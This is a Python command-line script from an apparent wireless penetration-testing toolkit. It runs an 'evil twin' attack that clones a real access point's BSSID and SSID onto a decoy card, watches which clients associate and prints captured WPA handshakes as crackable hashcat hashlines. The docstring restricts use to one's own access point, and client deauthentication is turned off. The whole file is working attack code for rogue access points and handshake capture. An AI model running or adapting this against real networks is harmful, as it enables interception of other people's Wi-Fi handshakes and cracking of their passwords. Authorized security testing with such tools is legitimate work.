"""Run the EvilTwin campaign from the CLI: clone a real AP's BSS onto a decoy, log what joins.

A thin wrapper over EvilTwinCampaign, so what this proves the Focus screen's EvilTwin button
inherits. Punting is off: no client is evicted from the real AP, so reconnect your test client by
hand. The campaign stops itself on a crackable capture and prints the hashline.

With --watch-card a second card parks on the real AP's channel, so the report can say which BSSID
each client actually joined - the twin's or the real one's.

    uv run python scripts/campaigns/eviltwin/twin.py --real-bssid aa:bb:cc:dd:ee:ff \\
        --decoy-card 8822bu [--watch-card 7925] [--real-channel 6] [--decoy-channel 1]

Live TX against a network you do not own is illegal. Point this only at your own AP.

Output prefixes: [+] ok   [*] step   [#] a measured number   [-] a problem.
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
from pathlib import Path

_HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(_HERE.parent.parent.parent / "src"))
sys.path.insert(0, str(_HERE.parent.parent))

from dev import select_device
from wifit3.campaigns.eviltwin.campaign import EvilTwinCampaign, EvilTwinInput, csa_target_channel
from wifit3.crack.hc22000_format import eapol_hashlines
from wifit3.device.manager import wlan_ifaces, wlan_close
from wifit3.dot11 import mac_to_str, str_to_mac
from wifit3.models import AccessPoint
from wifit3.wlan.array import WlanArray

_LOCALLY_ADMINISTERED = 0x02
_POLL_SEC = 0.25
_SCAN_TIMEOUT_SEC = 60.0


def _log_to_stdout() -> None:
    """INFO from the twin's responder and the campaign only; driver chatter stays quiet."""
    handler = logging.StreamHandler(sys.stdout)
    handler.setFormatter(logging.Formatter("    %(message)s"))
    logging.basicConfig(level=logging.WARNING, handlers=[handler])
    for name in ("wifit3.campaigns.eviltwin.fake_ap", "wifit3.campaigns.eviltwin.campaign"):
        logging.getLogger(name).setLevel(logging.INFO)


def _decoy_bssid(real_bssid: str, two_cards: bool) -> str:
    """With two cards the decoy sits on its own channel, so it can clone the BSSID exactly. On one
    card it must differ: flip the locally-administered bit, which no real vendor MAC can collide with."""
    if two_cards:
        return real_bssid
    octets = bytearray(str_to_mac(real_bssid))
    octets[0] ^= _LOCALLY_ADMINISTERED
    return mac_to_str(bytes(octets))


async def _find_target(array: WlanArray, bssid: str, channel: int) -> AccessPoint | None:
    """The sink's AccessPoint for ``bssid`` once it has a beacon (the campaign needs the frame and
    its arrival time for the twin's TSF). Tunes to ``channel``, or hops every channel when it is 0."""
    if channel:
        print(f"[*] listening for {bssid} on ch {channel}")
        for iface in array.members:
            await iface.set_channel(channel)
    else:
        print(f"[*] hopping to find {bssid}")
        await array.start_hopping()
    waited = 0.0
    try:
        while waited < _SCAN_TIMEOUT_SEC:
            ap = array.access_points.get(bssid)
            if ap is not None and ap.last_beacon_frame and ap.ssid_bytes:
                print(f"[+] {bssid} '{ap.ssid_displayable}' on ch {ap.channel} "
                      f"({len(ap.last_beacon_frame)} B beacon)")
                return ap
            await asyncio.sleep(_POLL_SEC)
            waited += _POLL_SEC
    finally:
        if not channel:
            await array.stop_hopping()
    print(f"[-] no beacon from {bssid} in {_SCAN_TIMEOUT_SEC:.0f}s")
    return None


def _report(campaign: EvilTwinCampaign, array: WlanArray) -> None:
    stats = campaign.fakeap.stats if campaign.fakeap is not None else None
    if stats is None:
        print("[-] the twin never started")
        return
    print(f"\n[#] probes: {stats.probes_direct} direct, {stats.probes_wildcard} wildcard")
    print(f"[#] auth: {stats.auth}   assoc: {stats.assoc}   M2: {stats.m2}")
    for client, rec in stats.clients.items():
        print(f"[#]   twin: {client} {rec.phase.name}")
    if not stats.clients:
        print("[#]   twin: no client reached auth")
    real = campaign.ap.bssid.lower()
    for client in array.clients.values():
        if (client.bssid or "").lower() == real:
            print(f"[#]   real AP: {client.mac} associated")
    _print_hashlines(campaign, array)


def _print_hashlines(campaign: EvilTwinCampaign, array: WlanArray) -> None:
    for bssid in {campaign.twin_bssid, campaign.ap.bssid.lower()}:
        ap = array.access_points.get(bssid)
        if ap is None:
            continue
        for handshake in ap.handshakes.values():
            for line in eapol_hashlines(ap.ssid_bytes or b"", handshake):
                print(f"[+] {line}")


async def main(args) -> None:
    _log_to_stdout()
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported cards found")
        return
    decoy = select_device(ifaces, args.decoy_card, log=lambda m: print(m))
    if decoy is None:
        return
    watch = None
    if args.watch_card:
        watch = select_device(ifaces, args.watch_card, log=lambda m: print(m))
        if watch is None:
            return
        if watch.instance_key == decoy.instance_key:
            print("[-] --decoy-card and --watch-card resolved to the same device")
            return
    try:
        await _run(args, decoy, watch)
    finally:
        await wlan_close([i for i in (decoy, watch) if i is not None])


async def _run(args, decoy, watch) -> None:
    array = WlanArray()
    for iface, role in ((decoy, "decoy"), (watch, "watch")):
        if iface is None:
            continue
        print(f"[*] {role}-card: {iface.description}")
        if not await iface.connect():
            print(f"[-] {role}-card connect failed")
            return
        array.attach(iface)

    real_bssid = args.real_bssid.lower()
    target = await _find_target(array, real_bssid, args.real_channel)
    if target is None:
        return

    two_cards = watch is not None
    decoy_bssid = args.decoy_bssid.lower() if args.decoy_bssid else _decoy_bssid(real_bssid, two_cards)
    decoy_channel = args.decoy_channel or (csa_target_channel(target.channel) if two_cards
                                           else target.channel)
    ssid_bytes = args.decoy_ssid.encode("utf-8") if args.decoy_ssid else target.ssid_bytes
    if watch is not None and watch.current_channel != target.channel:
        await watch.set_channel(target.channel)

    reason = EvilTwinCampaign.ineligible_reason(target)
    if reason is not None:
        print(f"[!] target is ineligible in the UI ({reason}); running anyway")
    evil_input = EvilTwinInput(twin_iface=decoy, punt_iface=decoy, twin_channel=decoy_channel,
                               twin_bssid=decoy_bssid, ssid_bytes=ssid_bytes,
                               punt_modes=(), punt_period_sec=None)
    campaign = EvilTwinCampaign(array, target, evil_input)
    print(f"[+] twin '{ssid_bytes.decode('utf-8', 'replace')}' as {decoy_bssid} on ch "
          f"{decoy_channel} (target {real_bssid} on ch {target.channel})")
    print("[*] no punting: reconnect your test client by hand. Ctrl-C to stop.\n")

    if not campaign.run(print):
        print("[-] another campaign already owns the radio")
        return
    try:
        while not campaign.done:
            await asyncio.sleep(_POLL_SEC)
    except (KeyboardInterrupt, asyncio.CancelledError):
        pass
    finally:
        await campaign.stop()
        if campaign.captured:
            print("\n[+] crackable capture")
        _report(campaign, array)


if __name__ == "__main__":
    p = argparse.ArgumentParser(description="Run the EvilTwin campaign from the CLI")
    p.add_argument("--real-bssid", required=True, help="BSSID of the AP to clone")
    p.add_argument("--real-channel", type=int, default=0,
                   help="the real AP's channel (default: hop every channel to find it)")
    p.add_argument("--decoy-bssid", default="",
                   help="the twin's BSSID (default: the real one with 2 cards, else its "
                        "locally-administered bit flipped)")
    p.add_argument("--decoy-ssid", default="", help="the twin's SSID (default: the real one)")
    p.add_argument("--decoy-channel", type=int, default=0,
                   help="the twin's channel (default: another channel in the real AP's band with "
                        "2 cards, else the real channel)")
    p.add_argument("--decoy-card", default="", help="substring of the card that hosts the twin")
    p.add_argument("--watch-card", default="",
                   help="substring of a second card to park on the real AP's channel")
    try:
        asyncio.run(main(p.parse_args()))
    except KeyboardInterrupt:
        pass
